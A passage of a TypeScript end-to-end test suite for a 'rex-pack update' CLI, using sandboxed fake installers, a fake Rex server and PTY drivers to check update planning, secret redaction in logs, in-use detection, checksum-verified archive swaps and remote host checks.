// The built `rex-pack update` end to end: `node dist/cli.js update` as a child process against a
// sandbox of fake CLIs (native, npm prefix, mise shim, Homebrew keg, custom wrapper), a stateful fake
// `rex` (server status, hosts, temporary sessions, restarts), fake supervisors, and a `ps` that only
// shows sandbox processes. The archive and remote-wrapper scripts run for real under /bin/sh.
import assert from "node:assert/strict";
import { spawn, spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  readdirSync,
  readFileSync,
  realpathSync,
  renameSync,
  rmSync,
  statSync,
  symlinkSync,
  unlinkSync,
  writeFileSync,
} from "node:fs";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { join } from "node:path";
import { type TestContext, test } from "node:test";
import { setTimeout as sleep } from "node:timers/promises";
import { Job, Store } from "../../src/store.ts";
import { displayWidth } from "../../src/ui/format.ts";
import { createLiveDisplay, type LiveDisplayStream } from "../../src/update/live.ts";
import { RexRemoteRunner } from "../../src/update/remote.ts";
import {
  applyUpdateEvent,
  liveStateFromPlan,
  type RenderOptions,
  renderLiveFrame,
  renderPlan,
  renderSettledLine,
  renderSummary,
  resolveRenderOptions,
} from "../../src/update/render.ts";
import {
  BOUND_EXIT,
  BOUND_RESTART_SCRIPT,
  boundRestartArgs,
  READ_STOP_RESULT_SCRIPT,
  type RestartOptions,
} from "../../src/update/rex-restart.ts";
import { type ExecutedUpdateReport, summarizeReport, type UpdateEvent } from "../../src/update/runner.ts";
import { LocalRunner, localRexExec, resolveRelease } from "../../src/update/runners.ts";
import {
  ARCHIVE_SCRIPT,
  extractFramedJson,
  extractFramedText,
  probeArgs,
  REMOTE_WRAPPER,
} from "../../src/update/scripts.ts";
import type { HostReport, TargetPlan, TargetResult, TargetSpec, UpdatePlan } from "../../src/update/types.ts";
import { DIST_CLI, tempDir } from "../helpers/mcp-harness.ts";

const HAS_PTY = spawnSync("python3", ["-c", "import pty"]).status === 0;
const REAL_PS = ["/bin/ps", "/usr/bin/ps"].find((p) => existsSync(p)) ?? "ps";
const TOKEN = "sk-live-SECRET1234567890abcdef";
const LEAKS = [TOKEN, "SECRET1234567890", "hunter2", "sig=abc123"];
const SERVER_PID = 999999;
const quote = (s: string) => `'${s.replaceAll("'", "'\\''")}'`;

type Run = { code: number | null; stdout: string; stderr: string };
type Sandbox = {
  root: string;
  bin: string;
  home: string;
  state: string;
  env: NodeJS.ProcessEnv;
  calls: () => string[];
  version: (name: string) => string;
};

function script(path: string, body: string): string {
  mkdirSync(join(path, ".."), { recursive: true });
  writeFileSync(path, `#!/bin/sh\n${body}\n`, { mode: 0o755 });
  return path;
}

function sandbox(t: TestContext, workers: object = {}): Sandbox {
  const root = realpathSync(tempDir(t, "rex-pack-update-e2e-"));
  const [bin, home, state] = [join(root, "bin"), join(root, "home"), join(root, "state")];
  for (const dir of [bin, home, state, join(root, "ver"), join(root, "sessions")]) mkdirSync(dir, { recursive: true });
  writeFileSync(join(root, "config.json"), JSON.stringify({ workers }));
  writeFileSync(join(root, "calls.log"), "");
  const paths = [bin, join(root, "npm", "bin"), join(root, "mise", "shims"), join(root, "brew", "bin")];
  for (const dir of paths) mkdirSync(dir, { recursive: true });
  const env: NodeJS.ProcessEnv = {
    PATH: [...paths, "/usr/bin", "/bin", "/usr/sbin", "/sbin"].join(":"),
    HOME: home,
    TMPDIR: process.env.TMPDIR,
    REX_PACK_CONFIG: join(root, "config.json"),
    REX_PACK_STATE_DIR: state,
    FAKE_ROOT: root,
    REAL_PS,
    LEAK_TOKEN: TOKEN,
    LANG: "en_US.UTF-8",
    TERM: "dumb",
  };
  fakePs(bin);
  script(join(bin, "sudo"), `echo "sudo $*" >>"$FAKE_ROOT/calls.log"; exit 1`);
  const calls = () => readFileSync(join(root, "calls.log"), "utf8").split("\n").filter(Boolean);
  const version = (name: string) => readFileSync(join(root, "ver", name), "utf8").trim();
  return { root, bin, home, state, env, calls, version };
}

/** `ps` that lists only sandbox processes, and reports the fake Rex server's pid as the running binary. */
function fakePs(bin: string): void {
  script(
    join(bin, "ps"),
    `pid=""; prev=""
for a in "$@"; do [ "$prev" = "-p" ] && pid=$a; prev=$a; done
if [ "$pid" = ${SERVER_PID} ]; then
  case "$*" in *ppid=*) printf '1 %s\\n' "$(cat "$FAKE_ROOT/running-binary")" ;; *) cat "$FAKE_ROOT/running-binary" ;; esac
  exit 0
fi
[ -n "$pid" ] && exec "$REAL_PS" "$@"
"$REAL_PS" "$@" | grep -F "$FAKE_ROOT"
exit 0`,
  );
}

/** A fake agent CLI whose version lives in ver/NAME; `update` bumps it and prints secrets. */
function fakeCli(sb: Sandbox, path: string, name: string, format: string, from: string, to: string): string {
  writeFileSync(join(sb.root, "ver", name), `${from}\n`);
  return script(
    path,
    `echo "${name} $*" >>"$FAKE_ROOT/calls.log"
v=$(cat "$FAKE_ROOT/ver/${name}")
case "$1" in
  --version) echo "${format}" ;;
  update) echo "updated with token=$LEAK_TOKEN from https://bob:hunter2@dl.example/pkg?sig=abc123"
    echo "Authorization: Bearer $LEAK_TOKEN" >&2; echo ${to} >"$FAKE_ROOT/ver/${name}" ;;
  serve) while :; do sleep 1; done ;;
  *) exit 2 ;;
esac`,
  );
}

/** claude (native), codex (npm under another prefix), grok (mise shim), agy (Homebrew keg). */
function installFakes(sb: Sandbox): void {
  const { root, bin } = sb;
  fakeCli(sb, join(bin, "claude"), "claude", "$v (Claude Code)", "2.1.0", "2.1.5");
  const codexJs = join(root, "npm", "lib", "node_modules", "@openai", "codex", "bin", "codex.js");
  fakeCli(sb, codexJs, "codex", "codex-cli $v", "0.40.0", "0.41.0");
  symlinkSync(codexJs, join(root, "npm", "bin", "codex"));
  script(
    join(bin, "npm"),
    `echo "npm $*" >>"$FAKE_ROOT/calls.log"
case "$*" in "prefix -g") echo /usr/local/fake-node ;;
  *"install -g @openai/codex@latest"*) echo "added 1 package, token=$LEAK_TOKEN"; echo 0.41.0 >"$FAKE_ROOT/ver/codex" ;;
  *) exit 1 ;;
esac`,
  );
  const grok = fakeCli(
    sb,
    join(root, "mise", "installs", "grok", "1.0.0", "bin", "grok"),
    "grok",
    "grok $v",
    "1.0.0",
    "1.1.0",
  );
  script(join(root, "mise", "shims", "grok"), `echo "grok-shim $*" >>"$FAKE_ROOT/calls.log"; exit 3`);
  script(
    join(bin, "mise"),
    `echo "mise $*" >>"$FAKE_ROOT/calls.log"
case "$*" in "which grok") echo ${quote(grok)} ;; "upgrade grok") echo 1.1.0 >"$FAKE_ROOT/ver/grok" ;; *) exit 1 ;; esac`,
  );
  const agy = fakeCli(
    sb,
    join(root, "brew", "Cellar", "agy", "1.0.0", "bin", "agy"),
    "agy",
    "agy $v",
    "1.0.0",
    "1.2.0",
  );
  symlinkSync(agy, join(root, "brew", "bin", "agy"));
  script(
    join(bin, "brew"),
    `echo "brew $*" >>"$FAKE_ROOT/calls.log"
case "$*" in
  --prefix) echo "$FAKE_ROOT/brew" ;;
  "list --versions rex") echo "rex $(cat "$FAKE_ROOT/ver/rex-disk" 2>/dev/null)" ;;
  "upgrade agy") echo 1.2.0 >"$FAKE_ROOT/ver/agy" ;;
  "upgrade rex") sh "$FAKE_ROOT/install-rex.sh" 1.1.0 && ln -sfn "$FAKE_ROOT/brew/Cellar/rex/1.1.0/bin/rex" "$FAKE_ROOT/brew/bin/rex" ;;
  *) exit 1 ;;
esac`,
  );
  script(join(bin, "claude-wrap"), `echo "claude-wrap $*" >>"$FAKE_ROOT/calls.log"; exec claude "$@"`);
}

// Linux dash needs the controlling terminal Rex provides for set -m. Keep the wrapper's
// stdout and stderr on their original pipes so the PTY cannot merge or translate them.
const SESSION_PTY = `
import os, pty, sys
out, err = os.dup(1), os.dup(2)
pid, master = pty.fork()
if pid == 0:
    os.dup2(out, 1)
    os.dup2(err, 2)
    os.execv(sys.argv[1], sys.argv[1:])
_, status = os.waitpid(pid, 0)
sys.exit(os.waitstatus_to_exitcode(status))
`;
const PTY_PREFIX = process.platform === "linux" ? ["python3", "-c", SESSION_PTY] : [];

// The fake `rex`: a node script with its state in fake-rex.json and one file per temporary session.
const FAKE_REX = String.raw`
import { appendFileSync, readdirSync, readFileSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { join } from "node:path";
const root = process.env.FAKE_ROOT;
const file = join(root, "fake-rex.json");
const st = JSON.parse(readFileSync(file, "utf8"));
const save = () => writeFileSync(file, JSON.stringify(st));
let args = process.argv.slice(2);
let sel = null;
if (args[0] === "-S") [sel, args] = [args[1], args.slice(2)];
const host = sel !== null ? (st.routes[sel] ?? null) : (process.env.FAKE_REX_AS ?? "local");
appendFileSync(join(root, "calls.log"), "rex " + (sel ? "-S " + sel + " " : "") + args.slice(0, 3).join(" ") + "\n");
const print = (v) => process.stdout.write(typeof v === "string" ? v : JSON.stringify(v) + "\n");
const fail = (msg, code = 1) => { process.stderr.write(msg + "\n"); process.exit(code); };
if (host === null) fail("connection refused");
const local = st.local;
function restart() {
  const disk = spawnSync(local.stable, ["version"], { encoding: "utf8" }).stdout.trim().replace(/^rex\s+/, "");
  Object.assign(local, { running: disk, instance: "inst-" + Date.now() + "-" + Math.random().toString(36).slice(2) });
  writeFileSync(join(root, "running-binary"), realpathSync(local.stable) + "\n");
  save();
}
function status() {
  if (host !== "local") return { host_id: st.remotes[host].hostId, instance_id: "remote-" + host, rex_version: "1.0.0", session_count: 0 };
  const tailscale = { https: { url: "https://me.tail.ts.net" }, dns_name: "me.tail.ts.net." };
  return { host_id: local.hostId, instance_id: local.instance, rex_version: local.running, session_count: local.sessions.length, pid: ${SERVER_PID}, tailscale };
}
const sessions = () => readdirSync(join(root, "sessions")).map((f) => JSON.parse(readFileSync(join(root, "sessions", f), "utf8")));
const [cmd, sub] = args;
if (cmd === "__restart") restart();
else if (cmd === "version") print("rex " + (process.env.REX_DISK_VERSION ?? local.running) + "\n");
else if (cmd === "server" && sub === "status") print(status());
else if (cmd === "server" && sub === "stop") {
  if (local.sessions.length > 0) fail("server is in use: " + local.sessions.length + " active session(s)");
  restart();
} else if (cmd === "hosts") print({ hosts: st.hosts });
else if (cmd === "ls") print({ sessions: host === "local" ? local.sessions : sessions().filter((s) => s.host === host).map((s) => ({ session_id: s.id, label: s.label })) });
else if (cmd === "new") {
  const argv = [...${JSON.stringify(PTY_PREFIX)}, ...args.slice(args.indexOf("--") + 1)];
  const id = "s" + Math.random().toString(36).slice(2, 10);
  const r = spawnSync(argv[0], argv.slice(1), { encoding: "utf8", env: { ...process.env, FAKE_REX_AS: host }, timeout: 120000 });
  writeFileSync(join(root, "sessions", id + ".json"), JSON.stringify({ id, host, label: args[1], out: r.stdout, code: r.status ?? 1 }));
  print({ session_id: id, initial_windows: [{ block_ids: ["b-" + id] }] });
} else if (cmd === "wait") print({ exit_code: sessions().find((s) => s.id === args[args.indexOf("-s") + 1]).code });
else if (cmd === "capture") print(sessions().find((s) => s.id === args[args.indexOf("-s") + 1]).out);
else if (cmd === "kill") rmSync(join(root, "sessions", sub + ".json"));
else fail("fake rex: unsupported " + args.join(" "), 2);
`;

function fakeRex(sb: Sandbox, state: object): void {
  writeFileSync(join(sb.root, "fake-rex.mjs"), FAKE_REX);
  writeFileSync(join(sb.root, "fake-rex.json"), JSON.stringify(state));
}

const rexState = (sb: Sandbox, extra: object = {}) => ({
  local: {
    hostId: "H-LOCAL",
    instance: "inst-1",
    running: "1.0.0",
    sessions: [],
    stable: join(sb.root, "brew", "bin", "rex"),
  },
  hosts: [],
  routes: {},
  remotes: {},
  ...extra,
});

/** Homebrew-installed `rex` 1.0.0 running under a verified launchd agent (or systemd user unit). */
function installRexServer(sb: Sandbox, sessions: object[]): void {
  const node = quote(process.execPath);
  writeFileSync(
    join(sb.root, "install-rex.sh"),
    `v=$1; d="$FAKE_ROOT/brew/Cellar/rex/$v/bin"; mkdir -p "$d"
printf '#!/bin/sh\\nREX_DISK_VERSION=%s exec %s "$FAKE_ROOT/fake-rex.mjs" "$@"\\n' "$v" ${quote(node)} >"$d/rex"
chmod 755 "$d/rex"; echo "$v" >"$FAKE_ROOT/ver/rex-disk"\n`,
  );
  spawnSync("/bin/sh", [join(sb.root, "install-rex.sh"), "1.0.0"], { env: sb.env });
  const cellar = join(sb.root, "brew", "Cellar", "rex", "1.0.0", "bin", "rex");
  symlinkSync(cellar, join(sb.root, "brew", "bin", "rex"));
  writeFileSync(join(sb.root, "running-binary"), `${cellar}\n`);
  fakeRex(sb, rexState(sb, { local: { ...rexState(sb).local, sessions } }));
  const unit = `ProgramArguments ${cellar} ${join(sb.root, "brew", "bin", "rex")} server run\n`;
  for (const dir of [join(sb.home, "Library", "LaunchAgents"), join(sb.home, ".config", "systemd", "user")])
    mkdirSync(dir, { recursive: true });
  writeFileSync(join(sb.home, "Library", "LaunchAgents", "com.superlogical.rex.server.plist"), unit);
  writeFileSync(join(sb.home, ".config", "systemd", "user", "rex.service"), unit);
  const restart = `${node} "$FAKE_ROOT/fake-rex.mjs" __restart`;
  script(
    join(sb.bin, "launchctl"),
    `echo "launchctl $*" >>"$FAKE_ROOT/calls.log"
case "$1" in print) printf '\\tpid = ${SERVER_PID}\\n\\tproperties = keepalive | runatload\\n' ;; kickstart) ${restart} ;; *) exit 1 ;; esac`,
  );
  script(
    join(sb.bin, "systemctl"),
    `echo "systemctl $*" >>"$FAKE_ROOT/calls.log"
case "$*" in *show*) printf 'LoadState=loaded\\nActiveState=active\\nMainPID=${SERVER_PID}\\nRestart=always\\n' ;; *restart*) ${restart} ;; *) exit 1 ;; esac`,
  );
  script(join(sb.bin, "systemd-run"), `while [ "$1" != systemctl ]; do shift; done; exec "$@"`);
}

function run(sb: Sandbox, args: string[]): Promise<Run> {
  const child = spawn(process.execPath, [DIST_CLI, "update", ...args], { cwd: sb.root, env: sb.env });
  let [stdout, stderr] = ["", ""];
  child.stdout.on("data", (c) => {
    stdout += c;
  });
  child.stderr.on("data", (c) => {
    stderr += c;
  });
  return new Promise((resolve) => child.on("close", (code) => resolve({ code, stdout, stderr })));
}

/** Run detached from this process tree, so the coordinator's ancestry holds no Rex process. */
async function runOrphaned(sb: Sandbox, args: string[]): Promise<Run> {
  const [out, err, code] = ["orphan.out", "orphan.err", "orphan.code"].map((f) => join(sb.root, f)) as [
    string,
    string,
    string,
  ];
  const line = `( ${quote(process.execPath)} ${quote(DIST_CLI)} update ${args.map(quote).join(" ")} >${quote(out)} 2>${quote(err)}; echo $? >${quote(code)} ) </dev/null >/dev/null 2>&1 &`;
  spawnSync("/bin/sh", ["-c", line], { cwd: sb.root, env: sb.env });
  for (let i = 0; i < 1200 && !existsSync(code); i++) await sleep(100);
  await sleep(50);
  return {
    code: Number(readFileSync(code, "utf8")),
    stdout: readFileSync(out, "utf8"),
    stderr: readFileSync(err, "utf8"),
  };
}

// Answers prompts in a real PTY: each step waits for its text, then types its reply. PTY_SIZE=ROWSxCOLS
// sets the terminal size.
const PTY_DRIVE = `
import json, os, pty, select, sys, time
steps = json.loads(os.environ.pop("PTY_STEPS"))
pid, fd = pty.fork()
if pid == 0:
    if os.environ.get("PTY_SIZE"):
        import fcntl, struct, termios
        rows, cols = map(int, os.environ.pop("PTY_SIZE").split("x"))
        fcntl.ioctl(1, termios.TIOCSWINSZ, struct.pack("HHHH", rows, cols, 0, 0))
    os.execv(sys.argv[1], sys.argv[1:])
buf, pos, i, deadline = b"", 0, 0, time.time() + 90
while time.time() < deadline:
    r, _, _ = select.select([fd], [], [], 0.2)
    if not r:
        continue
    try:
        data = os.read(fd, 4096)
    except OSError:
        break
    if not data:
        break
    buf += data
    sys.stdout.buffer.write(data)
    if i < len(steps) and steps[i][0].encode() in buf[pos:]:
        pos = len(buf)
        time.sleep(0.3)
        os.write(fd, steps[i][1].encode())
        i += 1
else:
    os.kill(pid, 9)
_, status = os.waitpid(pid, 0)
sys.exit(os.waitstatus_to_exitcode(status))
`;

function runPty(sb: Sandbox, args: string[], steps: Array<[string, string]>): Run {
  const env = { ...sb.env, PTY_STEPS: JSON.stringify(steps) };
  const out = spawnSync("python3", ["-c", PTY_DRIVE, process.execPath, DIST_CLI, "update", ...args], {
    cwd: sb.root,
    env,
    encoding: "utf8",
    timeout: 120_000,
  });
  return { code: out.status, stdout: out.stdout.replaceAll("\r\n", "\n"), stderr: out.stderr };
}

type PublicTarget = { targetId: string; status: string; reason: string | null; method: string; note: string | null };
type PublicResult = PublicTarget & {
  beforeVersion: string | null;
  afterVersion: string | null;
  logPath: string | null;
};
type PublicHost = { hostLabel: string; hostId: string | null; isLocal: boolean; status: string; error: string | null };
type PlanJson = {
  hosts: Array<PublicHost & { targets: PublicTarget[] }>;
  warnings?: string[];
  cleanupWarnings?: string[];
};
type ReportJson = { exitCode: number; hosts: Array<PublicHost & { results: PublicResult[] }> };

function parse<T>(r: Run): T {
  try {
    return JSON.parse(r.stdout) as T;
  } catch {
    assert.fail(`not JSON (exit ${r.code}):\n${r.stdout}\n${r.stderr}`);
  }
}

const targetsOf = (plan: PlanJson) => new Map(plan.hosts[0]!.targets.map((t) => [t.targetId, t]));
const resultsOf = (report: ReportJson) => new Map(report.hosts[0]!.results.map((r) => [r.targetId, r]));
const ranUpdate = (calls: string[]) =>
  calls.filter((c) => !c.startsWith("rex ") && /\b(update|upgrade|install)\b/.test(c));

function logFiles(sb: Sandbox): string[] {
  const dir = join(sb.state, "updates");
  if (!existsSync(dir)) return [];
  return readdirSync(dir).flatMap((run) => readdirSync(join(dir, run)).map((f) => join(dir, run, f)));
}

function assertNoLeaks(text: string, where: string): void {
  for (const leak of LEAKS) assert.ok(!text.includes(leak), `${where} leaked ${leak}`);
}

const WRAPPER = { "my-claude": { use: "claude", command: "claude-wrap" } };

test("dry run plans each install method, never runs an update, and skips what is missing", async (t) => {
  const sb = sandbox(t, WRAPPER);
  installFakes(sb);
  const r = await run(sb, ["--local", "--dry-run", "--json"]);
  assert.equal(r.code, 0, r.stderr);
  const plan = parse<PlanJson>(r);
  assert.equal(plan.hosts.length, 1);
  assert.equal(plan.hosts[0]!.isLocal, true);
  const t2 = targetsOf(plan);
  assert.deepEqual(
    [...t2.values()].map((x) => [x.targetId, x.status, x.method]),
    [
      ["claude", "planned", "native"],
      ["codex", "planned", "npm"],
      ["agy", "planned", "homebrew"],
      ["pi", "skipped", "unknown"],
      ["grok", "planned", "mise"],
      ["muse", "skipped", "unknown"],
      ["dsh", "skipped", "unknown"],
      ["my-claude", "skipped", "custom_wrapper"],
      ["rex-server", "skipped", "unknown"],
    ],
  );
  assert.equal(t2.get("pi")!.reason, "not_installed");
  assert.equal(t2.get("muse")!.reason, "not_installed");
  assert.equal(t2.get("dsh")!.reason, "not_installed");
  assert.equal(t2.get("rex-server")!.reason, "not_installed");
  assert.equal(t2.get("my-claude")!.reason, "custom_wrapper");
  assert.match(t2.get("codex")!.note ?? "", /npm prefix .*\/npm/);
  assert.deepEqual(ranUpdate(sb.calls()), [], "a dry run must not update anything");
  assert.ok(!sb.calls().some((c) => c.startsWith("claude-wrap") || c.startsWith("sudo") || c.startsWith("grok-shim")));
  assert.deepEqual(logFiles(sb), []);
});

test("--local --yes updates through each method with 0600 redacted logs and no sudo", {
  timeout: 120_000,
}, async (t) => {
  const sb = sandbox(t, WRAPPER);
  installFakes(sb);
  const r = await run(sb, ["--local", "--yes", "--json"]);
  assert.equal(r.code, 0, `${r.stdout}\n${r.stderr}`);
  const results = resultsOf(parse<ReportJson>(r));
  const outcome = (id: string) => {
    const x = results.get(id)!;
    return [x.status, x.beforeVersion, x.afterVersion];
  };
  assert.deepEqual(outcome("claude"), ["updated", "2.1.0", "2.1.5"]);
  assert.deepEqual(outcome("codex"), ["updated", "0.40.0", "0.41.0"]);
  assert.deepEqual(outcome("grok"), ["updated", "1.0.0", "1.1.0"]);
  assert.deepEqual(outcome("agy"), ["updated", "1.0.0", "1.2.0"]);
  for (const id of ["pi", "muse", "dsh", "my-claude", "rex-server"])
    assert.equal(results.get(id)!.status, "skipped", id);
  const calls = sb.calls();
  assert.ok(calls.includes("claude update"));
  assert.ok(
    calls.some((c) => /^npm --prefix \S+\/npm install -g @openai\/codex@latest$/.test(c)),
    calls.join("\n"),
  );
  assert.ok(calls.includes("mise upgrade grok") && calls.includes("brew upgrade agy"));
  assert.ok(!calls.some((c) => /^(sudo|claude-wrap|grok-shim|pi|muse|dsh) /.test(c)), calls.join("\n"));
  assertNoLeaks(r.stdout + r.stderr, "report");
  const logs = logFiles(sb);
  assert.equal(logs.length, 4);
  assert.equal(statSync(join(logs[0]!, "..")).mode & 0o777, 0o700);
  for (const log of logs) {
    assert.equal(statSync(log).mode & 0o777, 0o600, log);
    const text = readFileSync(log, "utf8");
    assertNoLeaks(text, log);
    assert.match(text, /exit code: 0/);
  }
  const claudeLog = readFileSync(results.get("claude")!.logPath!, "utf8");
  assert.match(claudeLog, /token=\*\*\*/);
  assert.match(claudeLog, /https:\/\/\*\*\*:\*\*\*@dl\.example\/pkg|https:\/\/dl\.example\/pkg/);
  assert.match(claudeLog, /version after: 2\.1\.5/);
});

function insertRunningJob(sb: Sandbox, id: string, workerName: string) {
  const store = new Store(join(sb.state, "jobs.sqlite"));
  const now = new Date().toISOString();
  store.insert(
    Job.parse({
      ...{ id, parent_block: "block:p", block_id: null, provider: "codex", model: "cli-default" },
      ...{ label: "busy", workdir: sb.root, job_dir: sb.root, status: "running", detail: null, created_at: now },
      ...{ sent_at: null, finished_at: null, worker_name: workerName },
    }),
  );
  store.close();
}

test("an active job and a live process keep a CLI in use until --force", { timeout: 120_000 }, async (t) => {
  const sb = sandbox(t);
  installFakes(sb);
  insertRunningJob(sb, "job-1", "codex");
  const grok = join(sb.root, "mise", "installs", "grok", "1.0.0", "bin", "grok");
  const live = spawn("/bin/sh", [grok, "serve"], { env: sb.env, stdio: "ignore" });
  t.after(() => live.kill("SIGKILL"));
  await sleep(300);
  const only = ["--only", "codex,grok,claude"];
  const plan = targetsOf(parse<PlanJson>(await run(sb, ["--local", "--dry-run", "--json", ...only])));
  assert.equal(plan.get("codex")!.reason, "in_use");
  assert.match(plan.get("codex")!.note ?? "", /in use/);
  assert.equal(plan.get("grok")!.reason, "in_use");
  assert.equal(plan.get("claude")!.status, "planned");
  const report = await run(sb, ["--local", "--yes", "--json", ...only]);
  assert.equal(report.code, 0, report.stderr);
  const results = resultsOf(parse<ReportJson>(report));
  assert.equal(results.get("codex")!.status, "skipped");
  assert.equal(results.get("grok")!.status, "skipped");
  assert.equal(sb.version("codex"), "0.40.0");
  assert.equal(sb.version("grok"), "1.0.0");
  assert.ok(!sb.calls().some((c) => c.startsWith("mise upgrade") || c.includes("install -g")));
  const forced = targetsOf(parse<PlanJson>(await run(sb, ["--local", "--dry-run", "--json", "--force", ...only])));
  for (const id of ["codex", "grok"]) {
    assert.equal(forced.get(id)!.status, "planned", id);
    assert.match(forced.get(id)!.note ?? "", /forced/);
  }
});

function buildRexArchive(sb: Sandbox) {
  const stage = join(sb.root, "stage", "rex-9.9.9");
  script(join(stage, "rex"), `echo "rex 9.9.9"`);
  const tarball = join(sb.root, "rex.tar.gz");
  assert.equal(spawnSync("tar", ["-czf", tarball, "-C", join(sb.root, "stage"), "rex-9.9.9"]).status, 0);
  const body = readFileSync(tarball);
  const sha = createHash("sha256").update(body).digest("hex");
  return { body, sha };
}

async function serve(t: TestContext, body: Buffer): Promise<string> {
  const server = createServer((req, res) => {
    if (req.url !== "/rex.tar.gz") return res.writeHead(404).end();
    res.writeHead(200, { "content-type": "application/gzip" }).end(body);
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  t.after(() => server.close());
  return `http://127.0.0.1:${(server.address() as AddressInfo).port}/rex.tar.gz`;
}

function archiveRun(sb: Sandbox, args: string[]): Promise<{ status: number | null; stdout: string; stderr: string }> {
  const child = spawn("/bin/sh", ["-c", ARCHIVE_SCRIPT, "rex-archive", ...args], { env: sb.env });
  let [stdout, stderr] = ["", ""];
  child.stdout.on("data", (c) => {
    stdout += c;
  });
  child.stderr.on("data", (c) => {
    stderr += c;
  });
  return new Promise((resolve) => child.on("close", (status) => resolve({ status, stdout, stderr })));
}

test("ARCHIVE_SCRIPT verifies SHA-256, swaps atomically, and leaves the binary alone on a bad hash", async (t) => {
  const sb = sandbox(t);
  const { body, sha } = buildRexArchive(sb);
  const url = await serve(t, body);
  const dir = join(sb.root, "opt", "rex");
  const dest = script(join(dir, "rex"), `echo "rex 1.0.0"`);
  const before = readFileSync(dest, "utf8");
  const leftovers = () => readdirSync(dir).filter((f) => f.startsWith(".rex-update."));

  const bad = await archiveRun(sb, [url, "0".repeat(64), "9.9.9", dest]);
  assert.equal(bad.status, 1);
  assert.match(bad.stderr, /SHA-256 mismatch .* was not changed/);
  assert.equal(readFileSync(dest, "utf8"), before);
  assert.deepEqual(leftovers(), []);

  const wrongVersion = await archiveRun(sb, [url, sha, "9.9.8", dest]);
  assert.equal(wrongVersion.status, 1);
  assert.match(wrongVersion.stderr, /reports '9\.9\.9', not 9\.9\.8/);
  assert.equal(readFileSync(dest, "utf8"), before);

  const ok = await archiveRun(sb, [url, sha, "9.9.9", dest]);
  assert.equal(ok.status, 0, ok.stderr);
  assert.match(ok.stdout, /version=9\.9\.9/);
  assert.equal(spawnSync(dest, ["version"], { encoding: "utf8" }).stdout.trim(), "rex 9.9.9");
  assert.equal(statSync(dest).mode & 0o111, 0o111);
  assert.deepEqual(leftovers(), []);
  const again = await archiveRun(sb, [url.replace("rex.tar.gz", "missing.tar.gz"), sha, "9.9.9", dest]);
  assert.match(again.stdout, /already at 9\.9\.9/);
});

function wrapper(sb: Sandbox, nonce: string, secs: number, expectHost: string, cmd: string[]) {
  const argv = [...PTY_PREFIX, "/bin/sh", "-c", REMOTE_WRAPPER, "w", nonce, String(secs), sb.root, expectHost, ...cmd];
  const r = spawnSync(argv[0]!, argv.slice(1), {
    env: sb.env,
    encoding: "utf8",
    timeout: 60_000,
  });
  const meta = extractFramedJson(r.stdout, `${nonce}x`) as { exitCode: number; timedOut: boolean; hostCheck: string };
  return {
    status: r.status,
    meta,
    out: extractFramedText(r.stdout, `${nonce}o`),
    err: extractFramedText(r.stdout, `${nonce}e`),
  };
}

test("REMOTE_WRAPPER frames redacted output, kills the whole group on timeout, and checks the host", {
  timeout: 60_000,
}, async (t) => {
  const sb = sandbox(t);
  const plain = wrapper(sb, "abc123", 30, "", ["/bin/sh", "-c", `echo "token=$LEAK_TOKEN"; echo oops >&2; exit 3`]);
  assert.equal(plain.status, 3);
  assert.deepEqual(plain.meta, { exitCode: 3, timedOut: false, hostCheck: "ok" });
  assert.equal(plain.out, "token=***\n");
  assert.equal(plain.err, "oops\n");

  const pidFile = join(sb.root, "grandchild.pid");
  const started = Date.now();
  const slow = wrapper(sb, "def456", 1, "", ["/bin/sh", "-c", `sleep 60 & echo $! >${quote(pidFile)}; wait`]);
  assert.equal(slow.status, 124);
  assert.equal(slow.meta.timedOut, true);
  assert.ok(Date.now() - started < 20_000);
  const grandchild = Number(readFileSync(pidFile, "utf8"));
  await sleep(200);
  assert.throws(() => process.kill(grandchild, 0), "the watchdog must kill the background grandchild too");

  fakeRex(sb, rexState(sb));
  script(join(sb.bin, "rex"), `exec ${quote(process.execPath)} "$FAKE_ROOT/fake-rex.mjs" "$@"`);
  const marker = join(sb.root, "ran");
  const wrong = wrapper(sb, "ghi789", 30, "H-OTHER", ["/bin/sh", "-c", `touch ${quote(marker)}`]);
  assert.equal(wrong.status, 125);
  assert.equal(wrong.meta.hostCheck, "mismatch");
  assert.equal(existsSync(marker), false);
  const right = wrapper(sb, "jkl012", 30, "H-LOCAL", ["/bin/sh", "-c", `touch ${quote(marker)}`]);
  assert.equal(right.meta.hostCheck, "ok");
  assert.equal(existsSync(marker), true);
});

test("fleet discovery groups host IDs, flags identity conflicts, probes remotes, and cleans up", {
  timeout: 120_000,
}, async (t) => {
  const sb = sandbox(t);
  installFakes(sb);
  script(join(sb.bin, "rex"), `exec ${quote(process.execPath)} "$FAKE_ROOT/fake-rex.mjs" "$@"`);
  const alpha = {
    "Alpha Studio": "A",
    "https://alpha.tail.ts.net": "A",
    "alpha-mini": "A",
    "https://alpha-mini.tail.ts.net": "A",
  };
  fakeRex(
    sb,
    rexState(sb, {
      hosts: [
        { label: "Alpha Studio", host_id: "H-A", endpoints: ["https://alpha.tail.ts.net"] },
        { label: "ALPHA STUDIO", host_id: "H-A", icon: "star", endpoints: [] },
        { label: "alpha-mini", host_id: "H-A", endpoints: ["https://alpha-mini.tail.ts.net"] },
        { label: "alpha-ssh", endpoints: ["ssh://alpha"] },
        { label: "imposter", host_id: "H-I", endpoints: ["https://me.tail.ts.net"] },
        { label: "recycled", host_id: "H-R", endpoints: ["https://old.tail.ts.net"] },
        { label: "ghost", host_id: "H-G", endpoints: [] },
      ],
      routes: {
        ...alpha,
        "alpha-ssh": "A",
        "ssh://alpha": "A",
        imposter: "I",
        recycled: "X",
        "https://old.tail.ts.net": "X",
      },
      remotes: { A: { hostId: "H-A" }, I: { hostId: "H-I" }, X: { hostId: "H-X" } },
    }),
  );
  const r = await run(sb, ["--dry-run", "--json", "--only", "codex", "--timeout", "60s"]);
  assert.equal(r.code, 1, "unreachable hosts make the run fail");
  const plan = parse<PlanJson>(r);
  const byLabel = new Map(plan.hosts.map((h) => [h.hostLabel, h]));
  const local = plan.hosts.find((h) => h.isLocal)!;
  assert.equal(local.hostId, "H-LOCAL");
  assert.equal(local.targets[0]!.status, "planned");
  const remote = byLabel.get("Alpha Studio")!;
  assert.equal(remote.status, "ok", remote.error ?? "");
  assert.equal(remote.hostId, "H-A");
  assert.equal(remote.targets[0]!.status, "planned");
